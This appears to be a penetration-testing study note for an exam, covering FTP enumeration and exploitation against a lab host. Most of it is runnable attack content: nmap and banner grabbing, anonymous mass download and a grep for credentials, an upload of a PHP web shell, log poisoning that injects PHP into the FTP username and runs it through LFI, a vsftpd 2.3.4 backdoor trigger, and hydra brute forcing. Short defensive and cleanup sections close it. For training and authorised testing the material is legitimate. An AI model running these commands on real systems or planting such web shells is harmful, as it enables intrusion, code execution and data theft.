# 📁 01_FTP
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

## 01 — FTP Enumeration

> [!TLDR]
> **WHEN:** Port 21 (FTP) or 990 (FTPS) is open.
>
> **FLOW:** BANNER GRAB → ANON LOGIN → READ/WRITE TEST → EXPLOIT MISCONFIG
>
> **PRIMARY CHECKS:** `ftp-anon`, `wget -m`, `put shell.php`, Log Poisoning
>
> **GOAL:** Access sensitive files, upload web shells, or pivot via log poisoning/LFI.

---

## 🎯 OBJECTIVE

Enumerate FTP services to identify anonymous access, writable directories, and misconfigurations that lead to RCE (via web shell upload) or information disclosure (via log poisoning or sensitive file retrieval).

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive FTP NSE Scan
nmap -p 21 --script "ftp-*" -sV 172.16.5.25 -oA ftp_nse

# Specific Anonymous Check
nmap -p 21 --script ftp-anon 172.16.5.25
```

## Manual

### Banner & Version

```bash
nc -nv 172.16.5.25 21
# Look for: vsftpd 3.0.3, ProFTPD 1.3.5, Pure-FTPd
```

### FTPS Certificate Inspection

```bash
# Extract hostname/email from cert if FTPS
openssl s_client -connect 172.16.5.25:21 -starttls ftp
```

> [!CHECK]
> **Interesting Findings:**
> - `Anonymous FTP login allowed`
> - Writable directories in anon root
> - Cert CN/SAN revealing internal hostnames
> - Specific vulnerable versions (vsftpd 2.3.4, ProFTPD 1.3.3c)

---

# 🧭 02 — DECISION TREE

```text
                     FTP PORT OPEN
                          │
                          ▼
                 Anonymous Login?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              List & Download   Brute Force / CVE
              (wget -m)         │
                    │           │
                    ▼           ▼
              Writable Dir?   Valid Creds?
                    │           │
                   YES          YES
                    │           │
                    ▼           ▼
              Upload Web Shell  Login & Repeat
              (RCE Vector)      Anon Steps
                    │
                    NO
                    │
                    ▼
              Log Poisoning?
              (LFI + /var/log/vsftpd.log)
                    │
                   YES
                    │
                    ▼
              Inject PHP in Username
              Trigger via LFI
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Anonymous Mass Download

> [!WHEN]
> Anonymous login is permitted.

### CHECK
```bash
ftp 172.16.5.25
# User: anonymous | Pass: anonymous
ls -la
```

### EXPLOIT
```bash
# Recursive download preserving structure
wget -m --no-passive ftp://anonymous:anonymous@172.16.5.25
```

### VERIFY
Search downloaded files for credentials, configs, or keys:
```bash
grep -rEi "password|secret|key|token" ./172.16.5.25/
```

---

## Attack Vector 2 — Web Shell Upload (RCE)

> [!WHEN]
> Anonymous (or authenticated) user has **write** permission AND the FTP directory is served by a web server.

### CHECK
```bash
ftp> put test.txt
ftp> ls test.txt
# Confirm upload succeeded
```

### EXPLOIT
```bash
# Create simple PHP shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload
ftp> binary
ftp> put shell.php
```

### VERIFY
```bash
curl "http://172.16.5.25/ftp_dir/shell.php?cmd=id"
```

> [!SUCCESS]
> Command output confirms RCE. Upgrade to reverse shell immediately.

---

## Attack Vector 3 — FTP Log Poisoning (LFI Chain)

> [!WHEN]
> No write access to web root, but LFI exists and `/var/log/vsftpd.log` is readable.

### CHECK
Confirm LFI works:
```bash
curl "http://172.16.5.25/page.php?file=/etc/passwd"
```

### EXPLOIT
```bash
# Inject PHP code as FTP username
ftp 172.16.5.25
Username: <?php system($_GET['cmd']); ?>
Password: anything

# Trigger via LFI
curl "http://172.16.5.25/page.php?file=/var/log/vsftpd.log&cmd=id"
```

> [!WARNING]
> The FTP server may reject the username, but it still gets logged. Verify the log path (`/var/log/vsftpd.log`, `/var/log/xferlog`, or `/var/log/pure-ftpd.log`).

---

## Attack Vector 4 — Known Vulnerabilities

> [!WHEN]
> Banner reveals a specific vulnerable version.

### CHECK
```bash
searchsploit vsftpd 2.3.4
searchsploit proftpd 1.3.5
```

### EXPLOIT
```bash
# vsftpd 2.3.4 Backdoor Example
nc 172.16.5.25 21
USER :)
PASS anything
# Shell opens on port 6200
nc 172.16.5.25 6200
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# RCE Verification
whoami && hostname && ip a

# File Access Verification
cat /etc/passwd
ls -la /var/www/html/
```

> [!SUCCESS]
> Confirmed code execution or sensitive data access.

---

# 🧹 05 — CLEANUP

> [!WARNING]
> Restore original state if required by RoE.

```bash
# Remove uploaded files
ftp> delete shell.php
ftp> delete test.txt

# Clear local artifacts
rm -rf ./172.16.5.25/
rm shell.php
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
FTP ENUMERATION
│
├── Anon Login → wget -m → Search Creds
├── Writable + Web Root → Upload Shell → RCE
├── LFI + Log Path → Poison Username → RCE
├── Known CVE → Searchsploit → Exploit
└── No Access → Brute Force / Move On
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal                | Command                                                       |
| ------------------- | ------------------------------------------------------------- |
| NSE Scan            | `nmap -p21 --script "ftp-*" 172.16.5.25`                            |
| Anon Login          | `ftp 172.16.5.25` → anonymous/anonymous                              |
| Mass Download       | `wget -m --no-passive ftp://anonymous:anonymous@172.16.5.25`         |
| Upload File         | `binary` → `put file.php`                                     |
| FTPS Cert Info      | `openssl s_client -connect 172.16.5.25:21 -starttls ftp`             |
| Log Poison          | Login with `<?php system($_GET['cmd']); ?>` as username       |
| Brute Force         | `hydra -L users.txt -P pass.txt ftp://172.16.5.25`                   |
| vsftpd 2.3.4 Backdoor | `USER :)` → `PASS x` → `nc 172.16.5.25 6200`                      |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector       | Detection                  | Mitigation                          |
| -------------------- | -------------------------- | ----------------------------------- |
| Anonymous Access     | Access logs                | Disable `anonymous_enable`          |
| Web Shell Upload     | File integrity monitoring  | Separate FTP/web roots; no write    |
| Log Poisoning        | Suspicious log entries     | Restrict LFI; sanitize log paths    |
| Brute Force          | Failed login spikes        | Fail2ban; account lockout           |
| Clear-text Creds     | Network sniffing           | Enforce FTPS/SFTP only              |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]
> **FTP is rarely the end goal—it’s the bridge.** Anonymous access gives you files; writable dirs give you shells; logs give you LFI chains. Always ask: *"What does this FTP access connect to?"*

> [!TLDR]
> **1. Banner → 2. Anon Login → 3. Read/Write Test → 4. Web Shell or Log Poison → 5. Verify → 6. Cleanup.**

---

Ready for **02_SSH** when you are.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

